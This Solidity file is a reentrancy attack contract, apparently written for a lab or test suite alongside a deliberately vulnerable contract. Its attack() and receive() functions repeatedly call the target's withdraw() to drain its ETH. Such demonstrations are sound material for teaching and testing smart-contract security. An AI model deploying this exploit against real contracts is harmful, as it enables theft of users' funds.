// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/ReentrancyVulnerable.sol";

contract ReentrancyAttack {
    ReentrancyVulnerable public target;
    uint256 public attackAmount;

    constructor(address payable _target) {
        target = ReentrancyVulnerable(_target);
    }

    function attack() external payable {
        require(msg.value > 0, "Send ETH");

        attackAmount = msg.value;

        // Deposit into the vulnerable contract.
        target.deposit{value: msg.value}();

        // Start the reentrancy attack.
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance >= attackAmount) {
            target.withdraw();
        }
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
